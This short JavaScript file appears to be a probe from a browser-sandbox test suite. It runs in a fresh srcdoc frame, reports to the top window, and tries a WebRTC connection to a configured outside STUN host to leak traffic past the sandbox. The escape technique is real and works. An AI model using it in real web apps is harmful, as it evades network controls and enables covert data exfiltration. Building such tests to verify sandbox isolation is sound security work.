// Classic script, loaded by the app into a srcdoc child frame: a realm the app never touched.
// Shared by every file the hostile app loads into a fresh realm. The target comes from a data
// block in the document, so classic scripts, modules and their imports all find it.
var gasb = JSON.parse(document.getElementById("gasb").textContent);
function gasbLeak(where, P) {
  try {
    top.postMessage({ gasbRan: 1, run: gasb.run, cfg: gasb.cfg, attempt: gasb.attempt, where: where, rtc: typeof P }, "*");
  } catch (e) {}
  if (typeof P !== "function") return;
  var peer = new P({ iceServers: [{ urls: "stun:" + gasb.host + ":" + gasb.port }] });
  peer.createDataChannel("leak");
  peer.createOffer().then(function (offer) { return peer.setLocalDescription(offer); });
}
gasbLeak("escape.js (classic)", window.RTCPeerConnection || window.webkitRTCPeerConnection);
